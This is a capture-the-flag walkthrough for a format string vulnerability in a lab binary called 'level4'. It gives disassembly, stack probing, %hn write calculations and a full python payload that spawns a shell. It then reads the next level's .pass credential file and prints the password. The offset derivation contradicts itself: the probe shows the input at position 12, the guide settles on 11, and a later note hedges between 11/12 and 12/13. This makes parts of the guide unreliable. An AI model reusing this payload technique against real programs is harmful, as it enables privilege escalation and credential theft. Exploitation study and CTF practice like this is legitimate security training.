# Intro
This guide describes the process used to exploit a format string vulnerability in the `level4` executable. The vulnerability allows arbitrary memory read and write due to unsafe usage of `printf(buffer)`.

The objective is to overwrite a specific memory location so that it matches a required magic value, ultimately triggering privilege escalation and execution of `system("/bin/sh")`.

# Exploit

The `level4` binary contains a format string vulnerability caused by passing user input directly into `printf`.

Because the format string is fully user-controlled, it is possible to:

- leak stack memory to determine argument layout
- identify the correct stack offset for controlled input
- perform arbitrary memory writes using `%n` / `%hn`

---

# Type of Exploit

## Format String Vulnerability

The vulnerability is caused by an unsafe call to `printf` where the user input is interpreted as the format string:

```c
printf(buffer);
```

Instead of a secure implementation such as:

```c
printf("%s", buffer);
```

This allows attacker-controlled format specifiers to be executed by the program, including:

- `%x` → leak stack values and memory contents
- `%p` → leak pointer addresses
- `%n` / `%hn` → write the number of printed characters into memory

# Step by step

## Step 0 – Execute the Binary with Random Input

The executable should first be tested using arbitrary input in order to observe its behavior.

Example:

```bash
./level4
AAAA.%x.%x.%x.%x.%x.%x
```

The output confirms that format specifiers are being interpreted, indicating a format string vulnerability.

---

## Step 1 – Identify the Format String Vulnerability

Look at disassembly to find Format String Vulnerability.

```bash
objdump -d level4
```

In disassemby of functions `<n>` and  `<p>` we find:

```bash

 804847a:	e8 d1 fe ff ff       	call   8048350 <fgets@plt>
 804847f:	8d 85 f8 fd ff ff    	lea    -0x208(%ebp),%eax
 8048485:	89 04 24             	mov    %eax,(%esp)
 8048488:	e8 b7 ff ff ff       	call   8048444 <p>


08048444 <p>:
 8048444:	55                   	push   %ebp
 8048445:	89 e5                	mov    %esp,%ebp
 8048447:	83 ec 18             	sub    $0x18,%esp
 804844a:	8b 45 08             	mov    0x8(%ebp),%eax
 804844d:	89 04 24             	mov    %eax,(%esp)
 8048450:	e8 eb fe ff ff       	call   8048340 <printf@plt>
 8048455:	c9                   	leave  
 8048456:	c3 
```

The program uses user input directly as the format string in `printf`:

```c
printf(buffer);
```

This allows the attacker to:

- Read stack memory using `%x`
- Locate argument positions
- Write to memory using `%n` / `%hn`

---

## Step 2 – Identify Target Address and Value

Look at disassembly to find a path to syscall `system`

```bash
objdump -d level4
```

In disassemby of function `<n>` we find:

```bash

 804848d:	a1 10 98 04 08       	mov    0x8049810,%eax
 8048492:	3d 44 55 02 01       	cmp    $0x1025544,%eax
 8048497:	75 0c                	jne    80484a5 <n+0x4e>
 8048499:	c7 04 24 90 85 04 08 	movl   $0x8048590,(%esp)
 80484a0:	e8 bb fe ff ff       	call   8048360 <system@plt>
```

### Target Memory Address

From the line `804848d` in disassembly above follows that the variable to overwrite is located at:

```text
0x08049810
```

### Required Value

From the line `8048492` in disassembly above follows that the value that must be written is:

```text
0x01025544
```

This is confirmed through static analysis of the binary.

---

## Step 3 – Determine Stack Offset

Stack offset is determined using format string probing to locate where our input buffer resides relative to the `printf` function's internal argument pointer.

Example input:

```bash
./level4
AAAA 0 %x 1 %x 2 %x 3 %x 4 %x 5 %x 6 %x 7 %x 8 %x 9 %x 10 %x 11 %x 12 %x 13 %x 14 %x 
```

The output shows our hex-encoded "AAAA" input:

```text
41414141
```

at position:

```text
12
```

Therefore, the correct offset is:

```text
11
```

> **Why the offset is 11:** The 12th format specifier printed our input. However, because our exploit payload will place two 4-byte target addresses at the very beginning of the format string, those 8 bytes will occupy the space of the 11th and 12th arguments on the stack. This means our data arguments effectively align at stack offsets **11** and **12** for direct parameter access.

---

## Step 4 – Analyze Write Strategy

Specifically, when printf processes a %n specifier, it calculates the total number of characters it has successfully printed up to that exact point. It then takes that integer value and writes it into the memory address provided by the current argument on the stack.

Direct writing of `0x01025544` using a single standard `%n` specifier is not feasible. To write that value as a single integer, `printf` would have to output 16,930,116 bytes of padding, which causes massive memory overhead, network timeouts, or program crashes.

To circumvent this, the target value is split into two 2-byte chunks using the `%hn` (half-word) length modifier, which writes a 16-bit unsigned short instead of a 32-bit integer.

### Value Breakdown

| Part | Target Value | Decimal Equivalent | Memory Offset |
|---|---|---|---|
| High bytes | `0x0102` | 258 | Target Address + 2 bytes |
| Low bytes | `0x5544` | 21828 | Target Address + 0 bytes |

---

## Step 5 – Address Layout

Two consecutive memory locations must be targeted to execute the partial 16-bit writes. Because x86 utilizes little-endian architecture, the least significant bytes are stored at the lower memory address.

```text
\x10\x98\x04\x08   (low half target: stores 0x5544)
\x12\x98\x04\x08   (high half target: stores 0x0102)
```

These target:

- lower 2 bytes (base variable address)
- upper 2 bytes (base variable address + 2)

of the same 32-bit variable.

---

## Step 6 – Calculate Padding

Format string writes rely entirely on the cumulative character count printed by `printf` up to that point in execution. 

### First Write

We must write the smaller numerical value first (`0x0102` = 258) to ensure our character counter only moves forward.

- 2 target addresses (4 bytes each) = 8 bytes already output by `printf`
- required padding = $258 - 8 = 250$

```text
%250c
```

---

### Second Write

To reach the larger value (`0x5544` = 21828), we calculate the difference from the current cumulative character count:

```text
21828 - 258 = 21570
```

```text
%21570c
```

> **Note on order:** Because `printf` can only increment its internal character counter, we write to the high-byte memory address first simply because its numerical value (258) is smaller than the low-byte value (21828).

---

## Step 7 – Construct Payload

The payload maps out our parameters sequentially on the stack. The two target addresses occupy the 11th and 12th positions relative to the `printf` argument pointer.

| Component | Purpose | Stack Position |
|---|---|---|
| `\x12\x98\x04\x08` | High half target address | Offset 11 (`%11$`) |
| `\x10\x98\x04\x08` | Low half target address | Offset 12 (`%12$`) |
| `%250c` | Generates 250 characters of padding | N/A |
| `%11$hn` | Writes cumulative count (258) to offset 11 | Points to High Target |
| `%21570c` | Generates 21,570 additional characters | N/A |
| `%12$hn` | Writes cumulative count (21828) to offset 12 | Points to Low Target |

Final payload structure:

```bash
(python -c 'print "\x12\x98\x04\x08" + "\x10\x98\x04\x08" + "%250c" + "%11$hn" + "%21570c" + "%12$hn"'; cat) | ./level4
```

*(Note: If your environment shifted the index positions during padding adjustments, verify whether you need `%11$hn/%12$hn` or `%12$hn/%13$hn` depending on whether an extra padding alignment block was introduced).*

---

## Step 8 – Execute Exploit

Run the final payload in the terminal interface, maintaining an open standard input stream (`cat`) to interact with any shell spawned by the successful overwrite:

```bash
(python -c 'print "\x12\x98\x04\x08" + "\x10\x98\x04\x08" + "%250c" + "%11$hn" + "%21570c" + "%12$hn"'; cat) | ./level4
```
## Step 9 – Retrieve Password

Once privilege escalation is achieved, retrieve the next level password:

```bash
cat /home/user/level5/.pass
```
# Pass

```text
0f99ba5e9c446258a69b290407a6c60859e9c2d25b26575cafc9ae6d75e9456a
```
